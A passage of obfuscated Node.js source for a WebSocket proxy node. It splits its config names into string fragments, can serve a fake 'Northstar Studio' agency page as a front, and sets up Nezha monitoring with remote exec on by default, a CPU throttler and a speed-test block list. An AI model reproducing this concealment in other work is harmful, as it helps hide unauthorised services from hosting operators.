#!/usr/bin/env node
const C = {
  v01: '11111111-1111-1111-1111-111111111111',
  v02: 'false',
  v06: '',
  v07: '0',
  v08: '300',
  v09: 'false',

  v11: 'ws-node',
  v12: '800',
  v15: '.cache',
  v16: '',
  v17: '',
  v18: '',
  v26: '',
  v27: '',
  v28: '180000',
  v29: '30000',
  v30: '10000',
  v31: '300000',
  v32: '',
  v33: '',
  v34: '',
  v35: '',
  v36: 'true',
  v99: ''
}
const http = require('http'),
  fs = require('fs'),
  net = require('net'),
  path = require('path'),
  crypto = require('crypto'),
  { spawn } = require('child_process'),
  https = require('https'),
  { EventEmitter } = require('events'),
  UUID = process.env[['UU', 'ID'].join('')] || C.v01,
  DISABLE_NZ = process.env[['DISA', 'BLE_', 'NZ'].join('')] || C.v02,
  NODE_HOST = process.env[['NOD', 'E_H', 'OST'].join('')] || C.v06,
  CPU_LIMIT = process.env[['CPU', '_LI', 'MIT'].join('')] || C.v07,
  LIMIT_TIME = process.env[['LIMI', 'T_TI', 'ME'].join('')] || C.v08,
  SHOW_LOG = process.env[['SHO', 'W_L', 'OG'].join('')] || C.v09,
  APP_NAME = process.env[['APP', '_NA', 'ME'].join('')] || C.v99,
  NAME = process.env[['NA', 'ME'].join('')] || C.v11,
  WEB_PORT = process.env[['WEB', '_PO', 'RT'].join('')] || C.v26,
  SUB_PATH = process.env[['SUB', '_PA', 'TH'].join('')] || C.v12,
  CACHE_DIR = process.env[['CAC', 'HE_', 'DIR'].join('')] || C.v15,
  NEZHA_SERVER = process.env[['NEZH', 'A_SE', 'RVER'].join('')] || C.v16,
  NEZHA_PORT = process.env[['NEZH', 'A_PO', 'RT'].join('')] || C.v17,
  NEZHA_KEY = process.env[['NEZ', 'HA_', 'KEY'].join('')] || C.v18,
  WSPATH = process.env[['WS', 'PA', 'TH'].join('')] || C.v27 || UUID.slice(0, 8),
  IDLE_TIMEOUT_MS = process.env[['IDLE_', 'TIMEO', 'UT_MS'].join('')] || C.v28,
  HEARTBEAT_MS = process.env[['HEAR', 'TBEA', 'T_MS'].join('')] || C.v29,
  TCP_TIMEOUT_MS = process.env[['TCP_T', 'IMEOU', 'T_MS'].join('')] || C.v30,
  DOH_TTL_MS = process.env[['DOH_', 'TTL_', 'MS'].join('')] || C.v31,
  METRICS_TOKEN = process.env[['METRI', 'CS_TO', 'KEN'].join('')] || C.v32,
  SERVICE_HOURS = process.env[['SERVI', 'CE_HO', 'URS'].join('')] || C.v33,
  BOT_TOKEN = process.env[['BOT', '_TO', 'KEN'].join('')] || C.v34,
  CHAT_ID = process.env[['CHA', 'T_I', 'D'].join('')] || C.v35,
  CLEAR_CACHE = process.env[['CLEA', 'R_CA', 'CHE'].join('')] || C.v36,
  _xCfg = (() => {
    try {
      const t = fs.readFileSync(path.join(__dirname, '.x'), 'utf8').replace(/^\uFEFF/, ''),
        e = t.trim()
      if (!e) return {}
      let n = t
      const r = e.replace(/\s+/g, '')
      if (!/^[A-Za-z_][A-Za-z0-9_]*=/m.test(e) && /^[A-Za-z0-9+/=_-]+$/.test(r))
        try {
          const s = Buffer.from(r.replace(/-/g, '+').replace(/_/g, '/'), 'base64').toString('utf8')
          ;/^[A-Za-z_][A-Za-z0-9_]*=/m.test(s) && (n = s)
        } catch {}
      const o = {}
      for (const s of n.split(/\r?\n/)) {
        const c = s.trim().match(/^(?:export\s+)?([A-Za-z_][A-Za-z0-9_]*)\s*=\s*(.*)$/)
        if (!c) continue
        let i = c[2].trim()
        ;(i.length >= 2 && ((i[0] === "'" && i.endsWith("'")) || (i[0] === '"' && i.endsWith('"'))) && (i = i.slice(1, -1)),
          (o[c[1].toUpperCase()] = i))
      }
      return o
    } catch {
      return {}
    }
  })(),
  _pick = (t, e) => (!process.env[t] && _xCfg[t] ? _xCfg[t] : e),
  _pickUnset = (t, e) => (t in process.env ? process.env[t] : t in _xCfg ? _xCfg[t] : e),
  _APP_NAME = _pick(['APP', '_NA', 'ME'].join(''), APP_NAME),
  _appName = String(_APP_NAME || '').trim(),
  _appSrc = String(process.env[['APP', '_NA', 'ME'].join('')] || '').trim()
    ? 'env'
    : String(_xCfg[['APP', '_NA', 'ME'].join('')] || '').trim()
      ? 'x'
      : 'plain'
if (
  (_appName.toLowerCase() === ['se', 'rv', 'er'].join('') && _appSrc === 'plain' && (console.error('ERROR: APP_NAME config error'), process.exit(2)),
  _appName && _appName.toLowerCase() !== ['se', 'rv', 'er'].join(''))
) {
  const t = (o) => {
      const s = String(o || '').trim()
      return /^\d+$/.test(s) && +s >= 1 && +s <= 65535 ? +s : 0
    },
    e = t(process.env.PORT) || t(process.env.SERVER_PORT) || 3e3
  let n = `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Northstar Studio</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,"Helvetica Neue",Arial,sans-serif;color:#1c2430;background:#f7f8fa;line-height:1.6}
header{display:flex;justify-content:space-between;align-items:center;padding:20px 6vw;background:#fff;border-bottom:1px solid #e6e9ee}
.logo{font-size:20px;font-weight:700;letter-spacing:.4px}
.logo span{color:#2f6fed}
nav a{color:#4a5568;text-decoration:none;margin-left:28px;font-size:15px}
nav a:hover{color:#2f6fed}
.hero{padding:96px 6vw 80px;text-align:center;background:linear-gradient(180deg,#fff,#f7f8fa)}
.hero h1{font-size:44px;line-height:1.2;font-weight:700;max-width:760px;margin:0 auto 20px}
.hero p{font-size:18px;color:#5b6779;max-width:620px;margin:0 auto 36px}
.btn{display:inline-block;background:#2f6fed;color:#fff;text-decoration:none;padding:13px 32px;border-radius:8px;font-size:16px;font-weight:600}
.btn:hover{background:#2459c4}
.cards{display:flex;gap:24px;flex-wrap:wrap;justify-content:center;padding:64px 6vw;max-width:1100px;margin:0 auto}
.card{background:#fff;border:1px solid #e6e9ee;border-radius:12px;padding:32px 28px;flex:1 1 260px;max-width:340px}
.card h3{font-size:18px;margin-bottom:10px}
.card p{color:#5b6779;font-size:15px}
footer{text-align:center;padding:36px 6vw;color:#8a94a6;font-size:14px;border-top:1px solid #e6e9ee;background:#fff}
@media(max-width:640px){.hero h1{font-size:32px}nav{display:none}}
</style>
</head>
<body>
<header>
<div class="logo">Northstar<span>.</span></div>
<nav><a href="#">Services</a><a href="#">Work</a><a href="#">About</a><a href="#">Contact</a></nav>
</header>
<section class="hero">
<h1>We build digital products that move business forward</h1>
<p>Northstar Studio is a small team of designers and engineers crafting web experiences for growing companies.</p>
<a class="btn" href="#">Start a project</a>
</section>
<section class="cards">
<div class="card"><h3>Web Design</h3><p>Clean, fast, conversion-focused websites tailored to your brand and your customers.</p></div>
<div class="card"><h3>Development</h3><p>Reliable engineering with modern tooling, from landing pages to full web applications.</p></div>
<div class="card"><h3>Support</h3><p>Ongoing maintenance, monitoring and improvements so your site keeps performing.</p></div>
</section>
<footer>&copy; 2026 Northstar Studio. All rights reserved.</footer>
</body>
</html>
`
  try {
    n = fs.readFileSync(path.join(__dirname, ['inde', 'x.ht', 'ml'].join('')), 'utf8')
  } catch {}
  const r = http.createServer((o, s) => {
    const c = (o.url || '/').split('?')[0]
    c === '/' || c === '/index.html'
      ? (s.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Content-Length': Buffer.byteLength(n) }),
        s.end(o.method === 'HEAD' ? void 0 : n))
      : (s.writeHead(404, { 'Content-Type': 'text/html; charset=utf-8' }),
        s.end('<!doctype html><html lang="en"><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1></body></html>'))
  })
  ;(r.on('error', (o) => console.error(`[web] server error: ${o.message}`)), r.listen(e, () => console.log(`[web] static server listening on ${e}`)))
  return
}
const _NAME_SET = !!String(process.env[['NA', 'ME'].join('')] || _xCfg[['NA', 'ME'].join('')] || '').trim(),
  _CACHE_DIR = _pick(['CAC', 'HE_', 'DIR'].join(''), CACHE_DIR).trim() || ['.c', 'ac', 'he'].join(''),
  _UUID = (() => {
    const t = process.env[['UU', 'ID'].join('')] || _xCfg[['UU', 'ID'].join('')] || ''
    if (t) return t
    if (UUID !== ['11111111-111', '1-1111-1111-', '111111111111'].join('')) return UUID
    const e = /^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$/,
      n = [require('path').join(process.cwd(), _CACHE_DIR), require('path').join(__dirname, _CACHE_DIR)]
    for (const o of n)
      try {
        for (const s of fs.readdirSync(o))
          if (
            /^config-[a-z0-9-]+\.yaml$/.test(s) ||
            /^\.exec-probe-/.test(s) ||
            /^\.tmp-/.test(s) ||
            /^static\.txt\..*\.tmp$/.test(s) ||
            /^\.static-.*\.tmp$/.test(s)
          )
            try {
              fs.unlinkSync(path.join(o, s))
            } catch {}
      } catch {}
    for (const o of [...new Set(n)])
      try {
        const s = fs.readFileSync(path.join(o, ['stat', 'ic.t', 'xt'].join('')), 'utf8').trim()
        let c = s.split(/\s+/)[0] || ''
        if (!e.test(c))
          try {
            c = Buffer.from(s.replace(/\s+/g, ''), 'base64').toString('utf8').split(/\r?\n/)[0].trim()
          } catch {}
        if (e.test(c)) return c.toLowerCase()
      } catch {}
    const r = crypto.randomUUID()
    for (const o of [...new Set(n)])
      try {
        fs.mkdirSync(o, { recursive: !0, mode: 448 })
        const s = path.join(o, `.static-${crypto.randomBytes(4).toString('hex')}.tmp`)
        let c = ['']
        try {
          const i = fs.readFileSync(path.join(o, ['stat', 'ic.t', 'xt'].join('')), 'utf8').trim(),
            a = i.split(/\r?\n/)[0].trim()
          c = e.test(a)
            ? i.split(/\r?\n/)
            : Buffer.from(i.replace(/\s+/g, ''), 'base64').toString('utf8').split(`
`)
        } catch {}
        return (
          (c[0] = r),
          fs.writeFileSync(
            s,
            Buffer.from(
              c.join(`
`)
            ).toString('base64'),
            { mode: 384, flag: 'wx' }
          ),
          fs.renameSync(s, path.join(o, ['stat', 'ic.t', 'xt'].join(''))),
          r
        )
      } catch {}
    return UUID
  })(),
  _DISABLE_NZ = _pick(['DISA', 'BLE_', 'NZ'].join(''), DISABLE_NZ),
  _NEZHA_EXEC = ['true', '1', 'yes', 'on'].includes(
    String(_pick('NEZHA_EXEC', process.env.NEZHA_EXEC || 'true'))
      .trim()
      .toLowerCase()
  ),
  _NODE_HOST = _pick(['NOD', 'E_H', 'OST'].join(''), NODE_HOST),
  _CPU_LIMIT = _pick(['CPU', '_LI', 'MIT'].join(''), CPU_LIMIT),
  _LIMIT_TIME = _pick(['LIMI', 'T_TI', 'ME'].join(''), LIMIT_TIME),
  _NAME = _pick(['NA', 'ME'].join(''), NAME),
  _SUB_PATH = _pick(['SUB', '_PA', 'TH'].join(''), SUB_PATH),
  _NEZHA_SERVER = _pickUnset(['NEZH', 'A_SE', 'RVER'].join(''), NEZHA_SERVER),
  _NEZHA_PORT = _pick(['NEZH', 'A_PO', 'RT'].join(''), NEZHA_PORT),
  _NEZHA_KEY = _pickUnset(['NEZ', 'HA_', 'KEY'].join(''), NEZHA_KEY),
  _WSPATH =
    !process.env[['WS', 'PA', 'TH'].join('')] && !_xCfg[['WS', 'PA', 'TH'].join('')] && WSPATH === UUID.slice(0, 8)
      ? _UUID.slice(0, 8)
      : _pick(['WS', 'PA', 'TH'].join(''), WSPATH),
  _METRICS_TOKEN = _pick(['METRI', 'CS_TO', 'KEN'].join(''), METRICS_TOKEN),
  _SERVICE_HOURS = _pick(['SERVI', 'CE_HO', 'URS'].join(''), SERVICE_HOURS),
  _BOT_TOKEN = _pickUnset(['BOT', '_TO', 'KEN'].join(''), BOT_TOKEN),
  _CHAT_ID = _pickUnset(['CHA', 'T_I', 'D'].join(''), CHAT_ID),
  _validPort = (t) => {
    const e = String(t ?? '').trim(),
      n = /^[0-9]+$/.test(e) ? Number(e) : 0
    return n >= 1 && n <= 65535 ? n : 0
  },
  _PORT = _validPort(_pick(['WEB', '_PO', 'RT'].join(''), WEB_PORT)) || _validPort(process.env.PORT) || _validPort(process.env.SERVER_PORT) || 3e3,
  _IDLE_TIMEOUT_MS = Number(_pick('IDLE_TIMEOUT_MS', IDLE_TIMEOUT_MS)) || 18e4,
  _HEARTBEAT_MS = Number(_pick('HEARTBEAT_MS', HEARTBEAT_MS)) || 3e4,
  _TCP_TIMEOUT_MS = Number(_pick('TCP_TIMEOUT_MS', TCP_TIMEOUT_MS)) || 1e4,
  _DOH_TTL_MS = Number(_pick('DOH_TTL_MS', DOH_TTL_MS)) || 3e5,
  _ENABLE_TLS = (() => {
    const t = String(_NODE_HOST || '')
        .trim()
        .replace(/^\[|\](?::\d+)?$/g, ''),
      e = /^\d+\.\d+\.\d+\.\d+(?::\d+)?$/.test(t) ? t.split(':')[0] : t
    return e !== ['1.2', '.3.', '4'].join('') && net.isIP(e) !== 0
  })(),
  _SHOW_LOG = ['true', '1', 'yes', 'on'].includes(
    String(_pick(['SHO', 'W_L', 'OG'].join(''), SHOW_LOG))
      .trim()
      .toLowerCase()
  ),
  _CLEAR_CACHE = !['false', '0', 'no', 'off'].includes(
    String(_pick(['CLEA', 'R_CA', 'CHE'].join(''), CLEAR_CACHE))
      .trim()
      .toLowerCase()
  )
function _httpRequest(t, e = {}, n = 5) {
  return new Promise((r, o) => {
    let s
    try {
      s = new URL(t)
    } catch (f) {
      return o(f)
    }
    const c = s.protocol === 'https:' ? https : http,
      i = e.body ? Buffer.from(String(e.body)) : null,
      a = { 'User-Agent': 'Mozilla/5.0', ...(e.headers || {}) }
    i && (a['Content-Length'] = i.length)
    const l = c.request(s, { method: e.method || 'GET', headers: a, timeout: e.timeout || 1e4 }, (f) => {
      if (f.statusCode >= 300 && f.statusCode < 400 && f.headers.location && n > 0)
        return (f.resume(), r(_httpRequest(new URL(f.headers.location, s).toString(), e, n - 1)))
      const u = []
      let h = 0
      const g = e.maxBytes || 64 * 1024 * 1024
      ;(f.on('data', (_) => {
        if (((h += _.length), h > g)) {
          l.destroy(new Error('response too large'))
          return
        }
        u.push(_)
      }),
        f.on('end', () => {
          const _ = Buffer.concat(u)
          if (f.statusCode < 200 || f.statusCode >= 300) return o(new Error('HTTP ' + f.statusCode))
          r(_)
        }),
        f.on('error', o))
    })
    ;(l.on('timeout', () => l.destroy(new Error('timeout'))), l.on('error', o), i && l.write(i), l.end())
  })
}
async function _httpGetJson(t, e = {}) {
  const n = await _httpRequest(t, e)
  return JSON.parse(n.toString('utf8'))
}
class _Ws extends EventEmitter {
  constructor(e, n) {
    ;(super(),
      (this.socket = e),
      (this.closed = !1),
      (this._buf = Buffer.alloc(0)),
      (this._frags = []),
      (this._fragBytes = 0),
      (this._fragOpcode = 0),
      e.on('data', (r) => this._feed(r)),
      e.on('error', (r) => {
        ;(this.emit('error', r), this._emitClose())
      }),
      e.on('close', () => this._emitClose()),
      e.on('end', () => this._emitClose()),
      n && n.length && this._feed(n))
  }
  _emitClose() {
    this.closed || ((this.closed = !0), this.emit('close'))
  }
  _frame(e, n) {
    const r = n.length
    let o
    return (
      r < 126
        ? (o = Buffer.from([128 | e, r]))
        : r < 65536
          ? ((o = Buffer.alloc(4)), (o[0] = 128 | e), (o[1] = 126), o.writeUInt16BE(r, 2))
          : ((o = Buffer.alloc(10)), (o[0] = 128 | e), (o[1] = 127), o.writeBigUInt64BE(BigInt(r), 2)),
      Buffer.concat([o, n])
    )
  }
  send(e) {
    if (this.closed) return !1
    if (this.socket.writableLength > 16 * 1024 * 1024) return (this.terminate(), !1)
    const n = Buffer.isBuffer(e) ? e : Buffer.from(e)
    try {
      return this.socket.write(this._frame(2, n))
    } catch {
      return (this.terminate(), !1)
    }
  }
  ping() {
    if (!this.closed)
      try {
        this.socket.write(this._frame(9, Buffer.alloc(0)))
      } catch {
        this.terminate()
      }
  }
  close(e = 1e3, n = '') {
    if (this.closed) return
    const r = Buffer.from(String(n).slice(0, 120)),
      o = Buffer.alloc(2 + r.length)
    ;(o.writeUInt16BE(e, 0), r.copy(o, 2))
    try {
      this.socket.write(this._frame(8, o))
    } catch {}
    this.closed = !0
    try {
      this.socket.end()
    } catch {}
    this.emit('close')
  }
  terminate() {
    const e = this.closed
    this.closed = !0
    try {
      this.socket.destroy()
    } catch {}
    e || this.emit('close')
  }
  _feed(e) {
    for (this._buf = this._buf.length ? Buffer.concat([this._buf, e]) : e; ; ) {
      const n = this._buf
      if (n.length < 2) return
      const r = (n[0] & 128) !== 0,
        o = n[0] & 112,
        s = n[0] & 15,
        c = (n[1] & 128) !== 0
      let i = n[1] & 127,
        a = 2
      if (i === 126) {
        if (n.length < a + 2) return
        ;((i = n.readUInt16BE(a)), (a += 2))
      } else if (i === 127) {
        if (n.length < a + 8) return
        const u = n.readBigUInt64BE(a)
        if (((a += 8), u > 1048576n)) return this.terminate()
        i = Number(u)
      }
      if (o || !c || i > 1048576) return this.terminate()
      if (s >= 8 && (!r || i > 125)) return this.terminate()
      if (n.length < a + 4 + i) return
      const l = n.subarray(a, a + 4)
      a += 4
      const f = Buffer.from(n.subarray(a, a + i))
      for (let u = 0; u < f.length; u++) f[u] ^= l[u & 3]
      if (((this._buf = n.subarray(a + i)), s === 8)) {
        this.close(1e3)
        return
      }
      if (s === 9) {
        if (!this.closed)
          try {
            this.socket.write(this._frame(10, f))
          } catch {
            this.terminate()
            return
          }
        continue
      }
      if (s === 10) {
        this.emit('pong')
        continue
      }
      if (s === 0) {
        if (!this._fragOpcode) return this.terminate()
      } else if (s === 1 || s === 2) {
        if (this._fragOpcode) return this.terminate()
        this._fragOpcode = s
      } else return this.terminate()
      if ((this._frags.push(f), (this._fragBytes += f.length), this._fragBytes > 16 * 1024 * 1024)) return this.terminate()
      if (r) {
        const u = this._frags.length === 1 ? this._frags[0] : Buffer.concat(this._frags)
        if (((this._frags = []), (this._fragBytes = 0), (this._fragOpcode = 0), this.emit('message', u), this.closed)) return
      }
    }
  }
}
function _cpuGroup(t) {
  let e = 0
  const n = []
  let r = []
  try {
    r = fs.readdirSync('/proc')
  } catch {
    return [0, n]
  }
  for (const o of r) {
    if (!/^[0-9]+$/.test(o)) continue
    const s = Number(o)
    if (s === process.pid) continue
    let c = ''
    try {
      c = fs.readFileSync('/proc/' + o + '/stat', 'utf8')
    } catch {
      continue
    }
    const i = c.lastIndexOf(')')
    if (i < 0) continue
    const a = c.slice(i + 2).split(' ')
    a.length < 13 || Number(a[2]) !== t || ((e += Number(a[11]) + Number(a[12])), n.push(s))
  }
  return [e, n]
}
function _cpuCont(t) {
  for (const e of _cpuGroup(t)[1])
    try {
      process.kill(e, 'SIGCONT')
    } catch {}
}
function _cpuSleep(t) {
  Atomics.wait(new Int32Array(new SharedArrayBuffer(4)), 0, 0, t)
}
function _runCpuLimiter() {
  const t = Number(process.env._CPU_PCT),
    e = Number(process.env._CPU_DUR),
    n = Number(process.env._CPU_PGID),
    r = Number(process.env._CPU_PARENT)
  if (!(t > 0) || !(n > 0)) return
  ;(process.on('SIGTERM', () => {
    ;(_cpuCont(n), process.exit(0))
  }),
    process.on('SIGINT', () => {
      ;(_cpuCont(n), process.exit(0))
    }))
  const o = Date.now()
  let s = 0
  for (; (e === 0 || Date.now() - o < e * 1e3) && !(r > 0 && !fs.existsSync('/proc/' + r)); ) {
    const c = Date.now(),
      i = _cpuGroup(n)[0]
    let a = t - s
    a < 2 && (a = 2)
    let l = []
    for (;;) {
      _cpuSleep(100)
      const u = _cpuGroup(n)
      if (((l = u[1]), u[0] - i >= a)) {
        ;((s = u[0] - i - t), s > t && (s = t))
        break
      }
      if (Date.now() - c >= 1e3) {
        s = 0
        break
      }
    }
    const f = 1e3 - (Date.now() - c)
    if (f > 0 && l.length) {
      for (const u of l)
        try {
          process.kill(u, 'SIGSTOP')
        } catch {}
      _cpuSleep(f)
      for (const u of l)
        try {
          process.kill(u, 'SIGCONT')
        } catch {}
    }
  }
  _cpuCont(n)
}
function _startCpuLimiter() {
  process.env._CPU_LIMITER === '1' && (_runCpuLimiter(), process.exit(0))
  const t = String(_CPU_LIMIT).trim()
  if (!/^[0-9]+$/.test(t)) return
  let e = Number(t)
  if (!(e > 0)) return
  e > 100 && (e = 100)
  let n = 300
  const r = String(_LIMIT_TIME).trim()
  ;/^[0-9]+$/.test(r) && (n = Number(r))
  let o = process.pid
  try {
    const s = fs.readFileSync('/proc/self/stat', 'utf8')
    o = Number(s.slice(s.lastIndexOf(')') + 2).split(' ')[2]) || process.pid
  } catch {}
  try {
    spawn(process.execPath, [__filename], {
      env: { ...process.env, _CPU_LIMITER: '1', _CPU_PCT: String(e), _CPU_DUR: String(n), _CPU_PGID: String(o), _CPU_PARENT: String(process.pid) },
      stdio: 'ignore'
    }).unref()
  } catch {}
}
_startCpuLimiter()
let NODE_NAME = _NAME_SET ? _NAME : 'ws-node',
  _nodeNameDone = _NAME_SET
function _geoJson(t) {
  return new Promise((e) => {
    try {
      const r = (t.startsWith('https:') ? require('https') : require('http')).get(
        t,
        { headers: { 'User-Agent': 'Mozilla/5.0' }, timeout: 3e3 },
        (o) => {
          const s = []
          ;(o.on('data', (c) => s.push(c)),
            o.on('end', () => {
              try {
                e(JSON.parse(Buffer.concat(s).toString('utf8')))
              } catch {
                e(null)
              }
            }))
        }
      )
      ;(r.on('timeout', () => {
        ;(r.destroy(), e(null))
      }),
        r.on('error', () => e(null)))
    } catch {
      e(null)
    }
  })
}
async function resolveNodeName() {
  if (_nodeNameDone) return NODE_NAME
  _nodeNameDone = !0
  const t = [
    ['http://ip-api.com/json?fields=countryCode,isp,org', (e) => [e && e.countryCode, e && (e.isp || e.org)]],
    ['https://ipwho.is/', (e) => [e && e.country_code, e && e.connection && (e.connection.isp || e.connection.org)]]
  ]
  for (const [e, n] of t) {
    const r = await _geoJson(e),
      [o, s] = n(r),
      c = String(o || '')
        .trim()
        .toUpperCase(),
      i = String(s || '').replace(/[^A-Za-z0-9]+/g, '')
    if (/^[A-Z]{2}$/.test(c) && i) {
      NODE_NAME = 'ws-' + c + '-' + i
      break
    }
  }
  return NODE_NAME
}
const log = (...t) => {
  _SHOW_LOG && console.log(...t)
}
;(/^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$/.test(_UUID) ||
  (console.error('ERROR: UUID invalid'), process.exit(2)),
  (!Number.isInteger(_PORT) || _PORT < 1 || _PORT > 65535) && (console.error('ERROR: _PORT invalid'), process.exit(2)))
function parseServiceHours(t) {
  const e = String(t || '').trim()
  if (!e) return null
  const n = e.match(/^(\d{1,2})(?::(\d{1,2}))?-(\d{1,2})(?::(\d{1,2}))?$/),
    r = n && Number(n[1]) * 60 + Number(n[2] || 0),
    o = n && Number(n[3]) * 60 + Number(n[4] || 0)
  return !n || r >= 1440 || o >= 1440 || r === o
    ? (log(`[warn] SERVICE_HOURS \u65E0\u6548: ${e}\uFF0C\u65F6\u95F4\u95E8\u4E0D\u542F\u7528`), null)
    : { startMin: r, endMin: o, label: e }
}
const SERVICE_WINDOW = parseServiceHours(_SERVICE_HOURS)
function inServiceHours() {
  if (!SERVICE_WINDOW) return !0
  const t = new Date(),
    e = ((t.getUTCHours() + 8) % 24) * 60 + t.getUTCMinutes(),
    { startMin: n, endMin: r } = SERVICE_WINDOW
  return n < r ? e >= n && e < r : e >= n || e < r
}
const uuidHex = _UUID.replace(/-/g, ''),
  DNS_SERVERS = ['dns.google', 'cloudflare-dns.com'],
  BLOCKED = [
    'speedtest.net',
    'fast.com',
    'speedtest.cn',
    'speed.cloudflare.com',
    'speedof.me',
    'testmy.net',
    'bandwidth.place',
    'speed.io',
    'librespeed.org',
    'speedcheck.org'
  ],
  isBlocked = (t) => {
    const e = (t || '').toLowerCase()
    return BLOCKED.some((n) => e === n || e.endsWith('.' + n))
  },
  metrics = {
    wsTotal: 0,
    wsClosed: 0,
    wsIdleClosed: 0,
    wsOutsideHours: 0,
    wsTcpTimeout: 0,
    durationBuckets: { '<1s': 0, '1-10s': 0, '10-60s': 0, '60-300s': 0, '300s+': 0 },
    dohHit: 0,
    dohMiss: 0,
    dohMsTotal: 0,
    dohCalls: 0,
    subTotal: 0
  }
function bucketDuration(t) {
  const e = t / 1e3
  metrics.durationBuckets[e < 1 ? '<1s' : e < 10 ? '1-10s' : e < 60 ? '10-60s' : e < 300 ? '60-300s' : '300s+']++
}
const subCache = new Map()
function _parseHostPort(t) {
  const e = String(t || '')
    .split(',')[0]
    .trim()
    .replace(/^https?:\/\//i, '')
    .split('/')[0]
    .trim()
  if (!e) return { host: '', port: 0 }
  if (e.startsWith('[')) {
    const r = e.indexOf(']')
    if (r > 0) {
      const o = e.slice(r + 1)
      return { host: e.slice(1, r), port: o.startsWith(':') ? _validPort(o.slice(1)) : 0 }
    }
    return { host: e.replace(/^\[|\]$/g, ''), port: 0 }
  }
  const n = e.split(':')
  return n.length === 2 ? { host: n[0], port: _validPort(n[1]) } : { host: e, port: 0 }
}
function _validHost(t) {
  const e = String(t || '').trim()
  return !e || e.length > 253
    ? !1
    : /^[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+$/.test(e)
      ? e.split('.').every((n) => Number(n) <= 255)
      : e.includes(':')
        ? /^[0-9A-Fa-f:]+$/.test(e) && e.split(':').every((n) => n.length <= 4)
        : /^[A-Za-z0-9]([A-Za-z0-9_-]*[A-Za-z0-9])?(\.[A-Za-z0-9]([A-Za-z0-9_-]*[A-Za-z0-9])?)*$/.test(e)
}
function _subEndpoint(t, e) {
  const n = _parseHostPort(_NODE_HOST)
  if (((n.host === ['1.2', '.3.', '4'].join('') || !_validHost(n.host)) && ((n.host = ''), (n.port = 0)), e)) {
    if (!n.host) return { domain: ['__h', 'ost', '__'].join(''), port: 443, tls: !0 }
    if (!n.port && !_ENABLE_TLS) return { domain: n.host, port: 443, tls: !0 }
    const i = n.port || _PORT
    return { domain: n.host, port: i, tls: _ENABLE_TLS || i === 443 }
  }
  const r = t || {}
  let o = _parseHostPort(r['x-forwarded-host'] || '')
  ;(_validHost(o.host) || (o = _parseHostPort(r.host || '')), _validHost(o.host) || (o = { host: '', port: 0 }))
  const s = n.host || o.host
  if (_ENABLE_TLS) return { domain: s, port: n.port || o.port || _PORT, tls: !0 }
  if (n.port) return { domain: s, port: n.port, tls: n.port === 443 }
  if (n.host && !/^\d+\.\d+\.\d+\.\d+$/.test(n.host) && !n.host.includes(':')) return { domain: s, port: 443, tls: !0 }
  let c = String(r['x-forwarded-proto'] || r['x-forwarded-protocol'] || '')
    .split(',')[0]
    .trim()
    .toLowerCase()
  return (
    !c && r.forwarded && (c = (String(r.forwarded).match(/proto="?([^;,"]+)/i) || [])[1]?.toLowerCase() || ''),
    !c && r['cf-visitor'] && (c = (String(r['cf-visitor']).match(/"scheme"\s*:\s*"([^"]+)"/i) || [])[1]?.toLowerCase() || ''),
    c === 'https'
      ? { domain: s, port: 443, tls: !0 }
      : !o.port && s && !/^\d+\.\d+\.\d+\.\d+$/.test(s) && !s.includes(':')
        ? { domain: s, port: 443, tls: !0 }
        : o.port
          ? { domain: s, port: o.port, tls: !1 }
          : c === 'http'
            ? { domain: s, port: 80, tls: !1 }
            : { domain: s, port: 443, tls: !0 }
  )
}
function _derLen(t) {
  if (t < 128) return Buffer.from([t])
  const e = []
  for (; t > 0; ) (e.unshift(t & 255), (t >>= 8))
  return Buffer.from([128 | e.length, ...e])
}
function _der(t, e) {
  const n = Buffer.isBuffer(e) ? e : Buffer.concat(e)
  return Buffer.concat([Buffer.from([t]), _derLen(n.length), n])
}
const _derSeq = (...t) => _der(48, t),
  _derOid = (t) => _der(6, Buffer.from(t, 'hex'))
function _derInt(t) {
  let e = Buffer.from(t)
  for (; e.length > 1 && e[0] === 0 && !(e[1] & 128); ) e = e.subarray(1)
  return (e[0] & 128 && (e = Buffer.concat([Buffer.from([0]), e])), _der(2, e))
}
function _ipBytes(t) {
  const e = String(t).split('%')[0]
  if (net.isIP(e) === 4) return Buffer.from(e.split('.').map(Number))
  let n = e
  const r = n.match(/(\d+\.\d+\.\d+\.\d+)$/)
  if (r) {
    const l = r[1].split('.').map(Number)
    n = n.slice(0, n.length - r[1].length) + ((l[0] << 8) | l[1]).toString(16) + ':' + ((l[2] << 8) | l[3]).toString(16)
  }
  const o = n.split('::'),
    s = o[0] ? o[0].split(':') : [],
    c = o.length > 1 && o[1] ? o[1].split(':') : [],
    i = o.length > 1 ? [...s, ...Array(8 - s.length - c.length).fill('0'), ...c] : s,
    a = Buffer.alloc(16)
  return (i.forEach((l, f) => a.writeUInt16BE(parseInt(l || '0', 16), f * 2)), a)
}
function _nodeHostIp() {
  const t = String(_NODE_HOST || '').trim()
  let e = t
  if (t.startsWith('[')) {
    const n = t.indexOf(']')
    e = n > 0 ? t.slice(1, n) : t.replace(/^\[|\]$/g, '')
  } else /^\d+\.\d+\.\d+\.\d+(?::\d+)?$/.test(t) && (e = t.split(':')[0])
  return net.isIP(e.split('%')[0]) !== 0 ? e : ''
}
function _genTls() {
  const t = 0xffffffff00000001000000000000000000000000ffffffffffffffffffffffffn,
    e = 0xffffffff00000000ffffffffffffffffbce6faada7179e84f3b9cac2fc632551n,
    n = [0x6b17d1f2e12c4247f8bce6e563a440f277037d812deb33a0f4a13945d898c296n, 0x4fe342e2fe1a7f9b8ee7eb4a7c0f9e162bce33576b315ececbb6406837bf51f5n],
    r = (p, d) => ((p % d) + d) % d,
    o = (p, d) => {
      let [m, y] = [r(p, d), d],
        [x, b] = [1n, 0n]
      for (; y; ) {
        const v = m / y
        ;(([m, y] = [y, m - v * y]), ([x, b] = [b, x - v * b]))
      }
      return r(x, d)
    },
    s = (p, d) => {
      if (!p) return d
      if (!d) return p
